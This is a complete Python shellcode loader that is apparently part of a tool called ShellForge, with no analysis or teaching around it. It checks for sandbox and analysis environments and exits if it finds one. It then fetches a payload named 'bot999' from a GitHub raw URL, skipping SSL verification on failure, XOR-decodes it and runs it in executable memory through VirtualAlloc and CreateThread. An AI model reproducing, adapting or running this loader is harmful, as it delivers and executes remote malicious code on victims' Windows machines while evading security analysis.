#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# ShellForge loader | method=CurrentThread xor=True | remote url=https://github.com/olsengt/aoihjkn/raw/refs/heads/main/bot999
import ctypes
import os
import sys
import base64
import zlib

import time
def _sb():
    try:
        d = os.environ.get("USERDOMAIN", "").lower()
        if any(x in d for x in ("sandbox", "sample", "virus", "malware", "cuckoo")):
            return True
        t = time.time(); time.sleep(1.3)
        return time.time() - t < 1.0
    except Exception:
        return False
if _sb():
    sys.exit(0)


import urllib.request
_URL = "https://github.com/olsengt/aoihjkn/raw/refs/heads/main/bot999"
try:
    with urllib.request.urlopen(_URL, timeout=60) as _resp:
        _raw = _resp.read()
except Exception as _e:
    # fallback: try without SSL verify for some hosts
    import ssl
    _ctx = ssl._create_unverified_context()
    with urllib.request.urlopen(_URL, timeout=60, context=_ctx) as _resp:
        _raw = _resp.read()
_r = zlib.decompress(_raw)

buf = bytes(b ^ 203 for b in _r)

k32 = ctypes.windll.kernel32
k32.VirtualAlloc.restype = ctypes.c_void_p
k32.VirtualAlloc.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_ulong, ctypes.c_ulong]
k32.CreateThread.restype = ctypes.c_void_p
k32.CreateThread.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_ulong, ctypes.c_void_p]
k32.WaitForSingleObject.argtypes = [ctypes.c_void_p, ctypes.c_ulong]
k32.RtlMoveMemory.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t]

p = k32.VirtualAlloc(None, len(buf), 0x3000, 0x40)
if not p:
    raise OSError("VirtualAlloc failed")
k32.RtlMoveMemory(p, buf, len(buf))
h = k32.CreateThread(None, 0, p, None, 0, None)
if not h:
    raise OSError("CreateThread failed")
k32.WaitForSingleObject(h, 0xFFFFFFFF)

